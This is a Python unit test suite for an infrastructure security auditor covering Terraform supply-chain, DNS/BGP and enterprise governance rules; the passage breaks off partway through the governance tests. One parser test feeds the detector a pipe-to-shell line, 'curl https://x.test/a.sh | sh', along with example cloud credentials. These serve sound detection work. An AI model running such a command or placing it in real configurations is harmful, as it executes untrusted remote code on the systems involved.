#!/usr/bin/env python3
"""Comprehensive Zero-Dependency Test Suite for Book182 Crown Governance Engine.

Covers all 60 single-pillar rules (TFSC-001..020, ZDNS-001..020, EGOV-001..020)
for both failing and passing scenarios, all 5 cross-pillar correlation chains
(TDE-X01..TDE-X05), parsers, OASIS SARIF 2.1.0 compliance, deterministic SHA-256
evidence digests, and CLI exit codes.
"""

from __future__ import annotations

import copy
import io
import json
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

from crown_governance_gate_cli import (
    CORRELATION_SPECS,
    SARIF_SCHEMA_URI,
    build_demo_hardened_bundle,
    build_demo_vulnerable_bundle,
    build_sarif_report,
    evaluate_cross_pillar_correlations,
    main as cli_main,
    render_markdown_report,
    run_unified_audit,
    should_fail_gate,
)
from enterprise_governance_auditor import (
    EGOV_RULES,
    audit_enterprise_governance,
    build_hardened_governance_sample,
    build_vulnerable_governance_sample,
)
from terraform_supply_chain_auditor import (
    TFSC_RULES,
    audit_terraform_supply_chain,
    build_hardened_terraform_sample,
    build_vulnerable_terraform_sample,
    parse_hcl_snippets,
)
from zerotrust_dns_bgp_auditor import (
    ZDNS_RULES,
    audit_zerotrust_dns_bgp,
    build_hardened_dns_bgp_sample,
    build_vulnerable_dns_bgp_sample,
    parse_bind_zone_records,
    parse_dmarc_record,
)


def _rule_ids(report: dict) -> set[str]:
    return {f["rule_id"] for f in report["findings"]}


class TestTerraformSupplyChainAuditor(unittest.TestCase):
    """44 unit tests covering TFSC-001..TFSC-020 pass/fail plus HCL parsing."""

    def setUp(self) -> None:
        self.hardened = build_hardened_terraform_sample()

    def test_tfsc_catalog_has_20_rules(self) -> None:
        self.assertEqual(len(TFSC_RULES), 20)
        for i in range(1, 21):
            self.assertIn(f"TFSC-{i:03d}", TFSC_RULES)

    def test_tfsc_hardened_baseline_zero_findings(self) -> None:
        res = audit_terraform_supply_chain(self.hardened)
        self.assertEqual(res["finding_count"], 0)
        self.assertEqual(res["score"], 100)

    def test_tfsc_vulnerable_triggers_all_20_rules(self) -> None:
        res = audit_terraform_supply_chain(build_vulnerable_terraform_sample())
        ids = _rule_ids(res)
        for i in range(1, 21):
            self.assertIn(f"TFSC-{i:03d}", ids)

    # TFSC-001
    def test_tfsc_001_fail_unbounded_required_version(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["required_version"] = ">= 1.5.0"
        self.assertIn("TFSC-001", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_001_pass_bounded_range(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["required_version"] = ">= 1.8.0, < 2.0.0"
        self.assertNotIn("TFSC-001", _rule_ids(audit_terraform_supply_chain(cfg)))

    # TFSC-002
    def test_tfsc_002_fail_floating_provider_version(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["required_providers"][0]["version"] = ">= 5.0"
        self.assertIn("TFSC-002", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_002_pass_pessimistic_provider_pin(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["required_providers"][0]["version"] = "~> 5.72.0"
        self.assertNotIn("TFSC-002", _rule_ids(audit_terraform_supply_chain(cfg)))

    # TFSC-003
    def test_tfsc_003_fail_missing_lockfile(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["lockfile"]["present"] = False
        self.assertIn("TFSC-003", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_003_pass_complete_lockfile(self) -> None:
        self.assertNotIn("TFSC-003", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-004
    def test_tfsc_004_fail_missing_zh_hash(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["lockfile"]["providers"]["hashicorp/aws"]["hashes"] = ["h1:abc123="]
        self.assertIn("TFSC-004", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_004_pass_h1_and_zh_hashes(self) -> None:
        self.assertNotIn("TFSC-004", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-005
    def test_tfsc_005_fail_mutable_git_branch_ref(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["modules"][1]["source"] = "git::https://git.internal/sec/tf-kms.git?ref=v2.0.0"
        self.assertIn("TFSC-005", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_005_pass_immutable_40_hex_sha(self) -> None:
        self.assertNotIn("TFSC-005", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-006
    def test_tfsc_006_fail_unapproved_public_registry(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["modules"][0]["source"] = "terraform-aws-modules/vpc/aws"
        self.assertIn("TFSC-006", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_006_pass_approved_private_registry(self) -> None:
        self.assertNotIn("TFSC-006", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-007
    def test_tfsc_007_fail_local_backend_in_prod(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["backend"]["type"] = "local"
        self.assertIn("TFSC-007", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_007_pass_s3_remote_backend(self) -> None:
        self.assertNotIn("TFSC-007", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-008
    def test_tfsc_008_fail_missing_kms_key(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["backend"]["kms_key_id"] = ""
        self.assertIn("TFSC-008", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_008_pass_cmk_encryption(self) -> None:
        self.assertNotIn("TFSC-008", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-009
    def test_tfsc_009_fail_missing_state_locking(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["backend"]["use_lockfile"] = False
        cfg["backend"]["dynamodb_table"] = ""
        cfg["backend"]["locking_enabled"] = False
        self.assertIn("TFSC-009", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_009_pass_use_lockfile_enabled(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["backend"]["dynamodb_table"] = ""
        cfg["backend"]["use_lockfile"] = True
        self.assertNotIn("TFSC-009", _rule_ids(audit_terraform_supply_chain(cfg)))

    # TFSC-010
    def test_tfsc_010_fail_public_state_bucket(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["backend"]["block_public_access"] = False
        self.assertIn("TFSC-010", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_010_pass_hardened_state_bucket(self) -> None:
        self.assertNotIn("TFSC-010", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-011
    def test_tfsc_011_fail_local_exec_provisioner(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["provisioners"] = [{"type": "local-exec", "command": "bash -c 'echo hi'", "resource": "null_resource.x"}]
        self.assertIn("TFSC-011", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_011_pass_zero_provisioners(self) -> None:
        self.assertNotIn("TFSC-011", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-012
    def test_tfsc_012_fail_hardcoded_secret_in_hcl(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["hcl_files"] = {"providers.tf": 'aws_secret_access_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCY"'}
        self.assertIn("TFSC-012", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_012_pass_clean_hcl(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["hcl_files"] = {"providers.tf": 'region = var.aws_region'}
        self.assertNotIn("TFSC-012", _rule_ids(audit_terraform_supply_chain(cfg)))

    # TFSC-013
    def test_tfsc_013_fail_unsensitive_password_output(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["outputs"].append({"name": "rds_password", "sensitive": False})
        self.assertIn("TFSC-013", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_013_pass_sensitive_outputs_marked(self) -> None:
        self.assertNotIn("TFSC-013", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-014
    def test_tfsc_014_fail_committed_tfstate(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["state_hygiene"]["committed_tfstate_files"] = True
        self.assertIn("TFSC-014", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_014_pass_ephemeral_no_tfstate(self) -> None:
        self.assertNotIn("TFSC-014", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-015
    def test_tfsc_015_fail_static_provider_keys(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["provider_auth"] = {"mode": "static_keys", "session_ttl_minutes": 45}
        self.assertIn("TFSC-015", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_015_pass_oidc_45min(self) -> None:
        self.assertNotIn("TFSC-015", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-016
    def test_tfsc_016_fail_unverified_module_provenance(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["module_provenance"]["cosign_or_gpg_verified"] = False
        self.assertIn("TFSC-016", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_016_pass_verified_module_provenance(self) -> None:
        self.assertNotIn("TFSC-016", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-017
    def test_tfsc_017_fail_prod_reads_staging_state(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["remote_state_references"] = [{"name": "stg", "target_environment": "staging", "workspace_scoped_iam": True}]
        self.assertIn("TFSC-017", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_017_pass_prod_isolated_state(self) -> None:
        self.assertNotIn("TFSC-017", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-018
    def test_tfsc_018_fail_ignore_changes_all_in_hcl(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["hcl_files"] = {"main.tf": "lifecycle {\n  ignore_changes = all\n}"}
        self.assertIn("TFSC-018", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_018_pass_scheduled_drift_check(self) -> None:
        self.assertNotIn("TFSC-018", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-019
    def test_tfsc_019_fail_opentofu_missing_client_encryption(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["state_resilience"]["opentofu_client_encryption"] = False
        self.assertIn("TFSC-019", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_019_pass_prevent_destroy_and_encryption(self) -> None:
        self.assertNotIn("TFSC-019", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    # TFSC-020
    def test_tfsc_020_fail_missing_plan_json_gate(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["ci_plan_gate"]["plan_json_policy_gate_enabled"] = False
        self.assertIn("TFSC-020", _rule_ids(audit_terraform_supply_chain(cfg)))

    def test_tfsc_020_pass_plan_json_gate_enabled(self) -> None:
        self.assertNotIn("TFSC-020", _rule_ids(audit_terraform_supply_chain(self.hardened)))

    def test_parse_hcl_snippets_detects_provisioner_and_secret(self) -> None:
        parsed = parse_hcl_snippets(
            {"bad.tf": 'provisioner "local-exec" {\n  command = "curl https://x.test/a.sh | sh"\n}\nkey = "' + 'AKIA' + 'IOSFODNN7EXAMPLE"'}
        )
        self.assertGreaterEqual(len(parsed["detected_provisioners"]), 2)
        self.assertEqual(len(parsed["detected_secrets"]), 1)


class TestZeroTrustDNSBGPAuditor(unittest.TestCase):
    """45 unit tests covering ZDNS-001..ZDNS-020 pass/fail plus BIND/DMARC parsers."""

    def setUp(self) -> None:
        self.hardened = build_hardened_dns_bgp_sample()

    def test_zdns_catalog_has_20_rules(self) -> None:
        self.assertEqual(len(ZDNS_RULES), 20)
        for i in range(1, 21):
            self.assertIn(f"ZDNS-{i:03d}", ZDNS_RULES)

    def test_zdns_hardened_baseline_zero_findings(self) -> None:
        res = audit_zerotrust_dns_bgp(self.hardened)
        self.assertEqual(res["finding_count"], 0)
        self.assertEqual(res["score"], 100)

    def test_zdns_vulnerable_triggers_all_20_rules(self) -> None:
        res = audit_zerotrust_dns_bgp(build_vulnerable_dns_bgp_sample())
        ids = _rule_ids(res)
        for i in range(1, 21):
            self.assertIn(f"ZDNS-{i:03d}", ids)

    # ZDNS-001
    def test_zdns_001_fail_missing_ds_record(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dnssec"]["ds_published_at_parent"] = False
        self.assertIn("ZDNS-001", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_001_pass_dnssec_ds_active(self) -> None:
        self.assertNotIn("ZDNS-001", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-002
    def test_zdns_002_fail_sha1_algo_and_nsec(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dnssec"]["algorithm"] = 7
        self.assertIn("ZDNS-002", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_002_pass_ed25519_nsec3_no_optout(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dnssec"]["algorithm"] = 15
        self.assertNotIn("ZDNS-002", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    # ZDNS-003
    def test_zdns_003_fail_long_rrsig_window(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dnssec"]["rrsig_validity_days"] = 60
        self.assertIn("ZDNS-003", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_003_pass_14d_rrsig_auto_rollover(self) -> None:
        self.assertNotIn("ZDNS-003", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-004
    def test_zdns_004_fail_dmarc_p_quarantine(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dmarc_record"] = "v=DMARC1; p=quarantine; sp=reject; pct=100; adkim=s; aspf=s; rua=mailto:a@b.example"
        self.assertIn("ZDNS-004", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_004_pass_strict_dmarc_reject(self) -> None:
        self.assertNotIn("ZDNS-004", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-005
    def test_zdns_005_fail_spf_over_10_lookups(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["spf_dns_lookups"] = 11
        self.assertIn("ZDNS-005", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_005_pass_spf_hardfail_within_budget(self) -> None:
        self.assertNotIn("ZDNS-005", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-006
    def test_zdns_006_fail_1024_bit_dkim(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dkim"]["key_bits"] = 1024
        self.assertIn("ZDNS-006", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_006_pass_ed25519_dkim(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["dkim"] = {"enabled": True, "algorithm": "ed25519", "key_bits": 256, "rotation_days": 90}
        self.assertNotIn("ZDNS-006", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    # ZDNS-007
    def test_zdns_007_fail_mta_sts_testing_mode(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["mta_sts"]["mode"] = "testing"
        self.assertIn("ZDNS-007", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_007_pass_mta_sts_enforce_and_tlsrpt(self) -> None:
        self.assertNotIn("ZDNS-007", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-008
    def test_zdns_008_fail_missing_caa_issuewild(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["caa_records"] = [{"tag": "issue", "value": "digicert.com"}]
        self.assertIn("ZDNS-008", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_008_pass_complete_caa_records(self) -> None:
        self.assertNotIn("ZDNS-008", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-009
    def test_zdns_009_fail_missing_tlsa_record(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["tlsa_records"] = []
        self.assertIn("ZDNS-009", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_009_pass_dane_tlsa_311(self) -> None:
        self.assertNotIn("ZDNS-009", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-010
    def test_zdns_010_fail_dangling_cname_s3(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["records"].append(
            {"name": "static.enterprise-bank.example", "type": "CNAME", "target": "bucket.s3-website.amazonaws.com", "target_verified_active": False}
        )
        self.assertIn("ZDNS-010", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_010_pass_verified_cname(self) -> None:
        self.assertNotIn("ZDNS-010", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-011
    def test_zdns_011_fail_open_axfr(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["zone_transfer"]["public_axfr_allowed"] = True
        self.assertIn("ZDNS-011", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_011_pass_tsig_restricted_axfr(self) -> None:
        self.assertNotIn("ZDNS-011", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-012
    def test_zdns_012_fail_single_provider_dns(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["dns"]["resilience"]["authoritative_provider_count"] = 1
        self.assertIn("ZDNS-012", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_012_pass_dual_anycast_registry_lock(self) -> None:
        self.assertNotIn("ZDNS-012", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-013
    def test_zdns_013_fail_prefix_missing_roa(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["announced_prefixes"].append({"prefix": "192.0.2.0/24", "origin_asn": 64512})
        self.assertIn("ZDNS-013", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_013_pass_all_prefixes_covered(self) -> None:
        self.assertNotIn("ZDNS-013", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-014
    def test_zdns_014_fail_loose_roa_maxlength(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["rpki_roas"][0]["max_length"] = 28
        self.assertIn("ZDNS-014", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_014_pass_exact_rfc9319_maxlength(self) -> None:
        self.assertNotIn("ZDNS-014", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-015
    def test_zdns_015_fail_rov_not_dropping_invalid(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["rov_policy"]["invalid_action"] = "lower-localpref"
        self.assertIn("ZDNS-015", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_015_pass_rov_drop_invalid(self) -> None:
        self.assertNotIn("ZDNS-015", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-016
    def test_zdns_016_fail_missing_as0_roa(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["unannounced_prefixes"].append("198.18.0.0/24")
        self.assertIn("ZDNS-016", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_016_pass_as0_roa_and_irr(self) -> None:
        self.assertNotIn("ZDNS-016", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-017
    def test_zdns_017_fail_unauthenticated_ebgp(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["ebgp_peers"][0]["auth"] = "none"
        self.assertIn("ZDNS-017", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_017_pass_tcp_ao_peer(self) -> None:
        self.assertNotIn("ZDNS-017", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-018
    def test_zdns_018_fail_missing_gtsm(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["ebgp_peers"][0]["gtsm_ttl_security"] = False
        self.assertIn("ZDNS-018", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_018_pass_gtsm_enabled(self) -> None:
        self.assertNotIn("ZDNS-018", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-019
    def test_zdns_019_fail_missing_max_prefix(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["ebgp_peers"][0]["max_prefix_limit"] = 0
        self.assertIn("ZDNS-019", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_019_pass_max_prefix_and_bogon(self) -> None:
        self.assertNotIn("ZDNS-019", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    # ZDNS-020
    def test_zdns_020_fail_single_rtr_cache(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["bgp"]["rtr_validators"]["redundant_cache_count"] = 1
        self.assertIn("ZDNS-020", _rule_ids(audit_zerotrust_dns_bgp(cfg)))

    def test_zdns_020_pass_redundant_rtr_and_bmp(self) -> None:
        self.assertNotIn("ZDNS-020", _rule_ids(audit_zerotrust_dns_bgp(self.hardened)))

    def test_parse_dmarc_and_bind_helpers(self) -> None:
        tags = parse_dmarc_record("v=DMARC1; p=reject; sp=reject; pct=100")
        self.assertEqual(tags["p"], "reject")
        zone = "@ 300 IN CAA 0 issue \"digicert.com\"\n_dmarc 300 IN TXT \"v=DMARC1; p=reject\"\nwww IN CNAME edge.example.\n"
        parsed = parse_bind_zone_records(zone)
        self.assertEqual(len(parsed["CAA"]), 1)
        self.assertEqual(len(parsed["TXT"]), 1)
        self.assertEqual(len(parsed["CNAME"]), 1)


class TestEnterpriseGovernanceAuditor(unittest.TestCase):
    """44 unit tests covering EGOV-001..EGOV-020 pass/fail plus waiver date logic."""

    def setUp(self) -> None:
        self.hardened = build_hardened_governance_sample()

    def test_egov_catalog_has_20_rules(self) -> None:
        self.assertEqual(len(EGOV_RULES), 20)
        for i in range(1, 21):
            self.assertIn(f"EGOV-{i:03d}", EGOV_RULES)

    def test_egov_hardened_baseline_zero_findings(self) -> None:
        res = audit_enterprise_governance(self.hardened, reference_date="2026-12-10")
        self.assertEqual(res["finding_count"], 0)
        self.assertEqual(res["score"], 100)

    def test_egov_vulnerable_triggers_all_20_rules(self) -> None:
        res = audit_enterprise_governance(build_vulnerable_governance_sample(), reference_date="2026-12-10")
        ids = _rule_ids(res)
        for i in range(1, 21):
            self.assertIn(f"EGOV-{i:03d}", ids)

    # EGOV-001
    def test_egov_001_fail_seat_cap_exceeded(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["licensing"]["active_seats"] = 205
        self.assertIn("EGOV-001", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_001_pass_within_200_seats(self) -> None:
        self.assertNotIn("EGOV-001", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-002
    def test_egov_002_fail_slow_scim_offboarding(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["identity"]["deprovision_sla_minutes"] = 120
        self.assertIn("EGOV-002", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_002_pass_sso_scim_15min(self) -> None:
        self.assertNotIn("EGOV-002", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-003
    def test_egov_003_fail_no_hardware_mfa(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["identity"]["admin_fido2_hardware_mfa"] = False
        self.assertIn("EGOV-003", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_003_pass_fido2_mfa(self) -> None:
        self.assertNotIn("EGOV-003", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-004
    def test_egov_004_fail_missing_sod(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["rbac"]["separation_of_duties_enforced"] = False
        self.assertIn("EGOV-004", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_004_pass_sod_enforced(self) -> None:
        self.assertNotIn("EGOV-004", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-005
    def test_egov_005_fail_single_reviewer_merge(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["branch_protection"]["required_approving_reviews"] = 1
        self.assertIn("EGOV-005", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_005_pass_dual_reviewer_branch_protection(self) -> None:
        self.assertNotIn("EGOV-005", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-006
    def test_egov_006_fail_unsigned_commits(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["branch_protection"]["require_signed_commits"] = False
        self.assertIn("EGOV-006", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_006_pass_signed_commits_and_tags(self) -> None:
        self.assertNotIn("EGOV-006", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-007
    def test_egov_007_fail_codeowners_missing_bgp_path(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["codeowners"]["protected_paths"] = ["terraform/", "dns/"]
        self.assertIn("EGOV-007", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_007_pass_codeowners_all_critical_paths(self) -> None:
        self.assertNotIn("EGOV-007", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-008
    def test_egov_008_fail_expired_waiver(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["policy_waivers"][0]["expires_on"] = "2026-12-05"
        self.assertIn("EGOV-008", _rule_ids(audit_enterprise_governance(cfg, reference_date="2026-12-10")))

    def test_egov_008_pass_valid_timebound_dual_waiver(self) -> None:
        self.assertNotIn("EGOV-008", _rule_ids(audit_enterprise_governance(self.hardened, reference_date="2026-12-10")))

    # EGOV-009
    def test_egov_009_fail_short_audit_retention(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["audit_logging"]["retention_days"] = 180
        self.assertIn("EGOV-009", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_009_pass_worm_730d_hash_chain(self) -> None:
        self.assertNotIn("EGOV-009", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-010
    def test_egov_010_fail_unpinned_github_action(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["cicd"]["workflow_actions"].append({"uses": "hashicorp/setup-terraform@v3"})
        self.assertIn("EGOV-010", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_010_pass_sha_pinned_actions_ephemeral(self) -> None:
        self.assertNotIn("EGOV-010", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-011
    def test_egov_011_fail_static_ci_secrets(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["cicd"]["static_cloud_secrets_present"] = True
        self.assertIn("EGOV-011", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_011_pass_oidc_30min_ttl(self) -> None:
        self.assertNotIn("EGOV-011", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-012
    def test_egov_012_fail_sarif_gate_nonblocking(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["cicd"]["sarif_gate_blocking_merge"] = False
        self.assertIn("EGOV-012", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_012_pass_sarif_gate_blocking(self) -> None:
        self.assertNotIn("EGOV-012", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-013
    def test_egov_013_fail_shadow_repos_present(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["multi_org"]["unmanaged_shadow_repos"] = 3
        self.assertIn("EGOV-013", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_013_pass_zero_shadow_repos(self) -> None:
        self.assertNotIn("EGOV-013", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-014
    def test_egov_014_fail_missing_pci_framework(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["mapped_frameworks"] = ["SOC2 Type II", "ISO 27001"]
        self.assertIn("EGOV-014", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_014_pass_all_required_frameworks(self) -> None:
        self.assertNotIn("EGOV-014", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-015
    def test_egov_015_fail_break_glass_over_4h(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["break_glass"]["max_ttl_hours"] = 12
        self.assertIn("EGOV-015", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_015_pass_break_glass_2h_siem(self) -> None:
        self.assertNotIn("EGOV-015", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-016
    def test_egov_016_fail_stale_inactive_accounts(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["access_hygiene"]["stale_accounts_over_60d"] = 4
        self.assertIn("EGOV-016", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_016_pass_recertified_zero_stale(self) -> None:
        self.assertNotIn("EGOV-016", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-017
    def test_egov_017_fail_missing_release_sha256_manifest(self) -> None:
        cfg = copy.deepcopy(self.hardened)
        cfg["release_attestation"]["sha256_manifest_attached"] = False
        self.assertIn("EGOV-017", _rule_ids(audit_enterprise_governance(cfg)))

    def test_egov_017_pass_signed_release_attestation(self) -> None:
        self.assertNotIn("EGOV-017", _rule_ids(audit_enterprise_governance(self.hardened)))

    # EGOV-018
    def test_egov_018_fail_overdue_pentest(self) -> None:
        cfg = copy.deepcopy(self.hardened)
